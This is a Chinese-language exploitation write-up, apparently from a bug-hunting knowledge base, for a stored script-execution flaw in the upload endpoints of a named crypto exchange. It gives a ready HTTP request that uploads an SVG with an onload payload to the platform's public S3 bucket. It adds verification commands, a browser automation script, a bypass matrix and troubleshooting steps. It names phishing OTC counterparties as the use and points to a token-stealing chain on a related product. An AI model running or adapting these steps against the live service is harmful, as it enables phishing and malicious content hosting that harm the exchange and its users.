# basekx /otc/commons/upload · /uc/u/file/upload：仅扩展名校验 → 含脚本 SVG 落公有 S3 桶并内联执行

**一句话**：上传接口只按 filename 末段做图片扩展名白名单，正文/Content-Type 不校验、不重编码、不强制 Content-Disposition，于是任意注册用户能把「含脚本的 SVG」写进平台公有 S3 桶，得到匿名可读且以 `image/svg+xml` 内联返回的直链，脚本在该 S3 源执行。
**但**：对象不在 www 同源域托管（/otc/<键> 403、/user/<键> 回 SPA、桶无 CORS），所以 **不能读 basekx 会话 Cookie，主站同源存储型 XSS 不成立**。价值面是「交易所自有存储域托管可执行 HTML/钓鱼页」。

关联：同族白标产品 AEGET 的 `/otc/commons/upload`（kb#6414）在某些部署有 `/img/otc` 同源 text/html 直通，能升级到同源 XSS。**打新目标先探 `/img/otc/<键>` 与 `/img/user/<键>`，有直通就走那条链，没有就只按本条的跨源结论定级。**

---

## 0. 前置条件

1. 一个有效 JWT —— 注册开放，任意自建账号即可：
   - `POST /uc/p/login/first`（form-urlencoded，密码 RSA 加密）
   - `POST /uc/p/login/second` 拿 token
2. 公共请求头（缺了常见 403/登录失效）：
   ```
   Authorization: <JWT>      # 原值，不加 Bearer
   platform: web
   version: 3.1.2           # 站点静态版本，缺省时边缘可能回 403 空体
   tenantId: 1
   lang: en
   ```
3. 本机有系统代理/TUN 时直连：`curl --noproxy '*'` 或 `requests(trust_env=False)`，避免代理改写 multipart。

## 1. 上传（可执行 SVG）

```http
POST /otc/commons/upload HTTP/1.1
Host: www.basekx.com
Authorization: <JWT>
platform: web
version: 3.1.2
tenantId: 1
lang: en
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="exec.svg"
Content-Type: image/png

<svg xmlns="http://www.w3.org/2000/svg" onload="document.title='PWNED';var d=document.createElement('div');d.id='xmark';document.documentElement.appendChild(d);"/>
--X--
```

响应（实测）：
```json
{"code":0,"msg":"success","data":"https://ekb25app.s3.ap-southeast-1.amazonaws.com/otc/2026111815170319079000143.svg"}
```

要点：
- 字段名 `file`；`/uc/u/file/upload` 同族，落 `user/` 前缀（`https://.../user/<ts>.svg`）。
- 部件 `Content-Type: image/png` **不影响**结果 —— 服务端不看它，只看文件名扩展名。
- 落点对象键由服务端生成（`<yyyymmddhhmmss><序号>.<ext>`），不可预测，只能用响应里的 `data`。
- 文件名里的目录穿越无效：`../../tz.svg` 仍落 `otc/<ts>.svg`（id 段被忽略）。

## 2. 回读判据（缺一不算）

```bash
U='https://ekb25app.s3.ap-southeast-1.amazonaws.com/otc/<ts>.svg'
# ① 匿名读：必须 200 + image/svg+xml，且无 Content-Disposition / CSP / X-Content-Type-Options
curl -sS --noproxy '*' -D - -o obj.svg "$U"
grep -iE '^(HTTP|content-type|content-disposition|content-security|x-content-type)' /tmp/h.txt

# ② 桶不可列举（预期 403 AccessDenied，不是漏洞）
curl -sS -o /dev/null -w '%{http_code}\n' "https://ekb25app.s3.ap-southeast-1.amazonaws.com/?list-type=2&max-keys=5"
```

```python
# ③ 真浏览器执行（只抓包/看头不算）
# playwright chromium --no-sandbox
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page()
    pg.goto(URL)
    print(pg.title(), pg.evaluate("document.contentType"),
          pg.evaluate("!!document.getElementById('xmark')"))
# 期望：PWNED / image/svg+xml / True
```

三条全绿 = 存储型 HTML/脚本在存储源执行成立。

## 3. 扩展名校验矩阵（用来确认判据是扩展名而不是内容）

| filename | 结果 |
|---|---|
| `a.png` `a.jpeg` `a.gif` `a.webp` `a.ico` `a.bmp` `a.svg` `a.SVG` | `code:0` 通过（扩展名大小写不敏感） |
| `a.txt` `a.html` `a.svg.html` `a.svgz` `a.xhtml` `a.xml` | `{"code":-1,"msg":"不支持的格式"}` |
| SVG 正文 + `filename="a.png"` | `code:0` 通过 → **内容零校验** |
| `filename="../../tz.svg"` | 通过，仍落 `otc/<ts>.svg`（穿越阴性） |
| 无 Authorization | `{"msg":"登录失效","code":403}` |

## 4. 同源性判定（决定定级，必须做）

```bash
K='2026111815170319079000143.svg'
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' "https://www.basekx.com/otc/$K"   # 实测 403
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' "https://www.basekx.com/user/$K" # 实测 200 text/html 7273（SPA index）
curl -sS -X OPTIONS -H 'Origin: https://evil.example' -D - -o /dev/null "$U"                                             # 无 ACAO
```

- `/otc/<键>` 403、`/user/<键>` 回 SPA、桶无 CORS ⇒ 对象不在主站源 ⇒ **不能读 `document.cookie` / 不能以 basekx 会话调 API** ⇒ 只按「跨源可执行内容托管 / 钓鱼」定级（medium），不要报同源 XSS。
- 若某部署存在 `/img/otc/<键>` 或 `/img/user/<键>` 且返回 `text/html` 原字节（AEGET 形态），则升级为同源存储型 XSS，按 kb#6414 的 weapon 页取 token。

## 5. 负面上报模板（本次实际结论）

- 成立：已认证上传只按扩展名校验；SVG 脚本在 **S3 源** 执行；对象长期匿名可读、无 CSP/Content-Disposition。
- 不成立：主站同源存储型 XSS（路径回落 SPA / 403）；Cookie 窃取（跨源 + 桶无 CORS）；路径穿越写任意键（键由服务端生成）。
- 用途：把 `otc/`、`user/` 前缀当”可信品牌域图床”投递可执行 SVG/HTML 给 OTC 对手方（聊天、凭证图场景）。

## 6. 常见失败原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 401 / `{"msg":"登录失效"}` | 缺 JWT 或头不全 | 补 platform/version/tenantId/lang，JWT 不加 Bearer |
| 403 空体 | 缺 `version` 头或走了不匹配的边缘 | 加 `version: 3.1.2`，直连 `--noproxy '*'` |
| `不支持的格式` | filename 末段不在白名单 | 用 `.svg`（不要 `.svgz/.html/双扩展名`，本目标全拒） |
| 对象 200 但 `text/plain`/附件下载 | 该部署加了 Content-Disposition 或 MIME 快照 | 该路径作废，改探 `/img/otc`、`/img/user` |
| 浏览器不执行脚本 | 用了 `<img>` 或无 SVG 命名空间 / 被 CSP（仅当有 CSP 头） | 用 `<svg xmlns=... onload=...>`，先确认响应头无 CSP |
| 想读 Cookie 但读不到 | 对象在 S3 源，跨源 | 这是预期；只有存在同源代理前缀时才可能升级 |